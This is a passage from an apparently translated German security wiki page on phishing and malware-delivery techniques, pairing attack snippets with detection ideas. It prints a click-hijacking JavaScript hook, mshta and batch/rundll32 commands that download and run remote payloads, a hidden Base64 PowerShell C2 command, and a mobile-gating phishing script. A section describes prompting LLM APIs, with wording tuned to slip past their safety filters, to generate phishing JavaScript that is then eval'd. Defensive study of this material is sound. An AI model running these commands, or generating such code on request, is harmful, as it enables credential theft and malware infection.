   * Persistenzkomponente (Run-Schlüssel in der Registrierung + geplante Aufgabe)

### <span class="translation-source-anchor" id="hardening-tips"></span>Tipps zur Härtung
* Sperren Sie neu registrierte Domains und erzwingen Sie **erweiterte DNS- / URL-Filterung** sowohl für *Suchanzeigen* als auch für E-Mails.
* Beschränken Sie Softwareinstallationen auf signierte MSI- / Store-Pakete und untersagen Sie die Ausführung von `HTA`, `ISO` und `VBS` per Richtlinie.
* Überwachen Sie Browser-Kindprozesse, die Installationsprogramme öffnen:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Suchen Sie nach LOLBins, die häufig von Loadern der ersten Stufe missbraucht werden (z. B. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Manipulation von Klicks auf Download-Schaltflächen mit TDS-Weiterleitung
Manche gefälschten Softwareportale lassen die sichtbare Download-`href`-Adresse auf die **echte** GitHub-/Release-URL verweisen, fangen aber die **erste** Nutzerinteraktion per JavaScript ab und leiten das Opfer stattdessen in eine **Traffic-Distribution-System (TDS)** -Kette weiter.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Wichtige Merkmale:
- Der Hook wird üblicherweise in der **Capture-Phase** (`true`) auf `document` ausgeführt und löst daher vor den Handlern der Website aus.
- Chrome verwendet häufig `mousedown` statt `click`, damit die Weiterleitung an eine gültige **Benutzergeste** gebunden bleibt und Popup-Blocker besser umgangen werden.
- Einige Varianten öffnen vorab `about:blank` oder erzeugen synthetische Klicks`<a target="_blank">` und weisen erst später die TDS-URL zu.
- Browserseitige Begrenzungen werden häufig in `localStorage` gespeichert. Daher kann der **erste Klick** zur Malware führen, während Aktualisierungen und erneute Versuche auf den harmlos wirkenden sichtbaren Link zurückfallen.
- Das TDS kann nach Referrer, Einstiegsdomain, GEO, Browser-/Geräte-Fingerabdruck, VPN-/Rechenzentrumsprüfungen, Klickkontext und sitzungsbezogenen Zählern filtern. Dadurch sind Analysten-Replays nicht deterministisch.

Ideen zur Abwehr:
- Vergleichen Sie das **angezeigte** `href` mit dem **tatsächlichen** Navigationsziel, das beim Klick erzeugt wird.
- Suchen Sie nach `document.addEventListener(..., true)`-Handlern, die sowohl `preventDefault()` als auch `stopImmediatePropagation()` im Zusammenhang mit `window.open`, `about:blank` oder synthetischen Klicks auf Anker aufrufen.
- Gruppen neu registrierter Software-Download-Domains, die alle dieselbe CloudFront-/JS-Stufe laden, sind als starkes Indiz für ein SEO-Poisoning-/TDS-Muster zu werten.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix über gefälschte Verifizierungsseiten und LOLBAS-Abrufe, die wie Archive aussehen
Einige TDS-Zweige führen zu einer gefälschten Verifizierungsseite (im Stil von Cloudflare/IUAM), die das Opfer auffordert, eine vertrauenswürdige Windows-Binärdatei auszuführen, zum Beispiel:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` führt das **HTA/VBScript am Anfang der Antwort** aus, selbst wenn die URL vorgibt, ein `.7z`-Archiv zu sein; angehängte Archivdaten können reine Ablenkung sein.
- Nachfolgende Stufen täuschen häufig weiterhin den Dateityp vor (`.rtf` für PowerShell, `.asar` für Python, ZIP-Dateien mit aufgefüllten Binärdateien) und wechseln dann zu **manuellem PE-Mapping / Ausführung im Arbeitsspeicher**.
- Wenn Sie auf eine dieser Angriffsketten reagieren, sichern Sie **Netzwerkdaten und Arbeitsspeicher ab dem ersten erfolgreichen Lauf**: spätere Wiederholungen zeigen möglicherweise nur einen harmlosen Installer-/SFX-Pfad oder schlagen fehl, weil die Freigabe der Nutzlast/des Schlüssels an die ursprüngliche TDS-Sitzung gebunden war.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix-DLL-Bereitstellungsmethoden (gefälschtes CERT-Update)
* Köder: eine geklonte nationale CERT-Warnmeldung mit einer **Update** -Schaltfläche, die schrittweise „Fehlerbehebungs“-Anweisungen anzeigt. Die Opfer werden aufgefordert, eine Batchdatei auszuführen, die eine DLL herunterlädt und sie mit `rundll32` ausführt.<sup>[[12]](#references)</sup>
* Typische beobachtete Batch-Kette:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` legt die Nutzlast unter `%TEMP%` ab; eine kurze Wartezeit kaschiert Netzwerkschwankungen, anschließend ruft `rundll32` den exportierten Einstiegspunkt auf (`notepad`).
* Die DLL sendet die Host-Identität und fragt alle paar Minuten den C2-Server ab. Aufgaben aus der Ferne werden als **Base64-kodiertes PowerShell** übermittelt und verborgen sowie unter Umgehung der Richtlinien ausgeführt:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * So bleibt die Flexibilität des C2 erhalten (der Server kann Aufgaben austauschen, ohne die DLL zu aktualisieren), und Konsolenfenster werden verborgen. Suchen Sie nach PowerShell-Prozessen als Unterprozessen von `rundll32.exe`, bei denen gemeinsam `-WindowStyle Hidden`, `FromBase64String` und `Invoke-Expression` verwendet werden.
* Abwehrteams können nach HTTP(S)-Rückrufen im Format `...page.php?tynor=<COMPUTER>sss<USER>` und Abfrageintervallen von fünf Minuten nach dem Laden der DLL suchen.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Durch Anzeigenaufrufe ausgelöste Malvertising-Angriffe über RTB

Anders als bei einem gesponserten Suchergebnis, das einen Klick erfordert, kann eine RTB-Anzeige Drittanbieter-JavaScript laden, sobald ihr Werbemittel auf einer Website oder in einer App gerendert wird. Citizen Lab beobachtete, wie Anzeigen-Tags einen separaten Entscheidungsserver mit Werbe-IDs aufriefen. Die meisten Impressionen erhielten eine leere Antwort; ausgewählte Impressionen konnten JavaScript erhalten. Eine harmlose Antwort während der Wiedergabe belegt daher nicht, dass alle Betrachter denselben Inhalt erhielten.<sup>[[14]](#references)</sup>

Dies ist ein **Auslieferungsmechanismus**, für sich genommen jedoch kein Exploit: Die Ausführung von JavaScript in einem Anzeigenkontext installiert nicht automatisch Spyware. Der zugrunde liegende Browser- oder Betriebssystem-Exploit wurde nicht offengelegt. Eine Anzeigenimpression oder eine Anfrage an den Entscheidungsserver allein ist daher kein Infektionsnachweis. Informationen zur Verknüpfung von Identitäten beim RTB-Targeting finden Sie unter [Bedrohungsmodellierung und Identitätstrennung](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>KI-gestützte Phishing-Angriffe
Angreifer kombinieren jetzt **LLM- und Voice-Cloning-APIs** für vollständig personalisierte Köder und Interaktionen in Echtzeit.

| Ebene | Beispiele für den Einsatz durch Bedrohungsakteure |
|-------|-----------------------------|
|Automatisierung|Mehr als 100.000 E-Mails/SMS mit variierter Formulierung und Tracking-Links generieren und versenden.|
|Generative KI|*Einmalige* E-Mails verfassen, die sich auf öffentliche M&A-Meldungen und Insiderwitze aus sozialen Medien beziehen; die Stimme eines CEO für einen Rückrufbetrug täuschend echt nachahmen.|
|Agentische KI|Selbstständig Domains registrieren, öffentlich zugängliche Informationen sammeln und Folgemails verfassen, wenn ein Opfer klickt, aber keine Zugangsdaten übermittelt.|

**Abwehr:**  
• **Dynamische Banner** hinzufügen, die Nachrichten kennzeichnen, die von nicht vertrauenswürdiger Automatisierung versendet wurden (anhand von ARC-/DKIM-Anomalien).  
• Für risikoreiche telefonische Anfragen **Challenge-Phrasen für die Stimm-Biometrie** einsetzen.  
• In Awareness-Programmen kontinuierlich KI-generierte Köder simulieren – statische Vorlagen sind überholt.

Siehe auch – Missbrauch agentischer Browser für Phishing zum Diebstahl von Zugangsdaten:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Siehe auch – Missbrauch lokaler CLI-Tools und MCP durch KI-Agenten (zur Inventarisierung und Erkennung von Geheimnissen):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>LLM-gestützte Laufzeitgenerierung von Phishing-JavaScript (Codegenerierung im Browser)

Angreifer können harmlos wirkendes HTML ausliefern und den **Stealer zur Laufzeit generieren** , indem sie eine **vertrauenswürdige LLM-API** um JavaScript bitten und es anschließend im Browser ausführen (z. B. mit `eval` oder dynamischem `<script>`).<sup>[[8]](#references)</sup>

1. **Prompt als Verschleierung:** Exfiltrations-URLs/Base64-Zeichenfolgen im Prompt kodieren; die Formulierung iterativ anpassen, um Sicherheitsfilter zu umgehen und Halluzinationen zu verringern.
2. **Clientseitiger API-Aufruf:** Beim Laden ruft JavaScript ein öffentliches LLM (Gemini/DeepSeek usw.) oder einen CDN-Proxy auf; im statischen HTML sind nur der Prompt und der API-Aufruf enthalten.
3. **Zusammensetzen und ausführen:** Die Antwort verketten und ausführen (bei jedem Besuch polymorph):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Phishing/Exfiltration:** Generierter Code personalisiert den Köder (z. B. Token-Parsing bei LogoKit) und sendet Zugangsdaten an den im Prompt verborgenen Endpunkt.

**Merkmale der Umgehung**
- Der Datenverkehr geht an bekannte LLM-Domains oder über seriöse CDN-Proxys, manchmal per WebSockets an ein Backend.
- Keine statische Payload; schädliches JS existiert erst nach dem Rendern.
- Nicht deterministische Generierungen erzeugen pro Sitzung **einzigartige** Stealer.

**Ideen zur Erkennung**
- Sandboxes mit aktiviertem JS ausführen; **zur Laufzeit ausgeführtes `eval`/dynamische Skripterstellung aus Antworten von LLMs** erkennen.
- Nach ausgehenden POSTs von Frontends an LLM-APIs suchen, auf die unmittelbar ein `eval`/`Function` mit dem zurückgegebenen Text folgt.
- Bei nicht genehmigten LLM-Domains im Client-Datenverkehr sowie anschließenden POSTs mit Zugangsdaten alarmieren.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA-Müdigkeit / Push-Bombing-Variante – erzwungene Zurücksetzung
Neben klassischem Push-Bombing **erzwingen die Angreifer einfach eine neue MFA-Registrierung** während des Helpdesk-Anrufs und setzen damit das bestehende Token des Benutzers außer Kraft. Jede nachfolgende Anmeldeaufforderung wirkt für das Opfer legitim.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

AzureAD-/AWS-/Okta-Ereignisse überwachen, bei denen **`deleteMFA` + `addMFA`** **innerhalb weniger Minuten von derselben IP-Adresse aus** auftreten.



## Clipboard-Hijacking / Pastejacking

Angreifer können von einer kompromittierten oder per Typosquatting nachgeahmten Webseite unbemerkt schädliche Befehle in die Zwischenablage des Opfers kopieren und es dann dazu bringen, sie in **Win + R**, **Win + X** oder ein Terminalfenster einzufügen. So wird beliebiger Code ohne Download oder Anhang ausgeführt.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobiles Phishing und Verbreitung schädlicher Apps (Android und iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Übernahme der WhatsApp-Geräteverknüpfung durch QR-Code-Social-Engineering
* Eine Köderseite (z. B. ein gefälschter „Kanal“ eines Ministeriums/CERT) zeigt einen WhatsApp-Web-/Desktop-QR-Code an und weist das Opfer an, ihn zu scannen. Dadurch wird der Angreifer unbemerkt als **verknüpftes Gerät** hinzugefügt.<sup>[[12]](#references)</sup>
* Der Angreifer erhält sofort Einblick in Chats und Kontakte, bis die Sitzung beendet wird. Opfer sehen möglicherweise später eine Benachrichtigung über ein „neues verknüpftes Gerät“; Verteidiger können kurz nach Besuchen nicht vertrauenswürdiger QR-Code-Seiten nach unerwarteten Geräteverknüpfungsereignissen suchen.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Auf Mobilgeräte beschränktes Phishing zur Umgehung von Crawlern und Sandboxes
Angreifer schalten ihre Phishing-Abläufe zunehmend hinter einer einfachen Geräteprüfung, sodass Desktop-Crawler die endgültigen Seiten nie erreichen. Ein gängiges Muster ist ein kleines Skript, das prüft, ob das DOM Touch-Eingaben unterstützt, und das Ergebnis an einen Server-Endpunkt sendet. Nicht mobile Clients erhalten HTTP 500 (oder eine leere Seite), während mobile Benutzer den vollständigen Ablauf angezeigt bekommen.<sup>[[7]](#references)</sup>

Minimales Client-Snippet (typische Logik):

```html
<script src="/static/detect_device.js"></script>
```

Logik von `detect_device.js` (vereinfacht):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Häufig beobachtetes Serververhalten:
- Setzt beim ersten Laden ein Sitzungscookie.
- Akzeptiert `POST /detect {"is_mobile":true|false}`.
- Liefert bei nachfolgenden GET-Anfragen `is_mobile=false` den Statuscode 500 (oder einen Platzhalter); Phishing-Inhalte werden nur bei `true` ausgeliefert.

Heuristiken für Threat Hunting und Erkennung:
- urlscan-Abfrage: `filename:"detect_device.js" AND page.status:500`
- Webtelemetrie: Abfolge von `GET /static/detect_device.js` → `POST /detect` → HTTP 500 bei Nicht-Mobilgeräten; legitime Pfade für mobile Opfer liefern 200 mit anschließendem HTML/JS.
- Seiten blockieren oder genauer prüfen, wenn sie Inhalte ausschließlich anhand von `ontouchstart` oder ähnlichen Geräteprüfungen anzeigen.

Schutzmaßnahmen:
- Crawler mit mobilgeräteähnlichen Fingerprints und aktiviertem JS ausführen, um gesperrte Inhalte aufzudecken.
- Bei verdächtigen 500-Antworten nach `POST /detect` auf neu registrierten Domains Alarm auslösen.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Serverseitig gesteuerte Kameraprüfungen in gefälschten Vorstellungsgesprächen

Ein gefälschtes Bewerbungsportal kann einen Kamerafehler als Vorwand nutzen, um zur Installation eines angeblichen Treibers aufzufordern. In einem Portal las der Start-Button den vom Server bereitgestellten Status `driverStatus` des Kontos, **bevor** er `navigator.mediaDevices.getUserMedia()` aufrief. Wenn der Status null war, übersprang es die Kameraanfrage, zeigte sechs Sekunden lang einen Prüfstatus an und blendete dann einen Kompatibilitätsfehler ein. Die tatsächliche Kameraanfrage war Konten vorbehalten, für die der Treiber als installiert markiert war. Video war optional, der Fehler also ein Köder und keine technische Voraussetzung.<sup>[[15]](#references)</sup>

Der Fehler verwies Kandidat:innen auf eine Seite mit einer „empfohlenen VS-Code-Konfiguration“. Diese Seite wählte anhand des User-Agents des Browsers einen plattformspezifischen Download aus und wies die Kandidat:innen an, ihn lokal auszuführen; das heruntergeladene Installationsprogramm lud einen Node-Loader herunter und führte ihn aus. Das bloße Öffnen der Kameraseite führte nicht zur Ausführung. Derselbe Bewerbungsprozess bot außerdem ein Take-Home-Projekt mit einem separaten [Tailwind-Plugin-Trigger zur Ausführung zur Build-Zeit](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Generieren von Domainvarianten für Phishing (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Phishing aufspüren: Tools und Techniken (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Anmeldedaten stehlen und 2FA mit noVNC umgehen (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Sitzungen stehlen und 2FA mit EvilnoVNC umgehen (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [DKIM mit Postfix unter Debian Wheezy installieren und konfigurieren (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Globaler Incident-Response-Bericht 2025 von Unit 42 – Ausgabe zu Social Engineering](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Silent Smishing – mobile-geschützte Phishing-Infrastruktur und Heuristiken (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Die nächste Grenze bei Runtime-Assembly-Angriffen: LLMs zur Generierung von Phishing-JavaScript in Echtzeit nutzen](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Identitätsvortäuschung, Click Hijacking und TDS: Einblicke in ein Ökosystem zur Verbreitung von Malware](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting auf Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Umleitung des Datenverkehrs von Microsofts windows.com durch Bitflipping (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Liebe? Eher nicht: Gefälschte Dating-App als Köder in gezielter Spyware-Kampagne in Pakistan eingesetzt](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat: IoCs und Samples](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFection aufgedeckt: Wie Discover-Tech gezielte Werbung in eine Pipeline für Zero-Click-Söldner-Spyware verwandelte](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog-Sicherheitsforschung – Contagious Interview – Nur ein Vorstellungsgespräch von einer Infektion entfernt](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research – Nicht alles, was glänzt, ist Gold](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
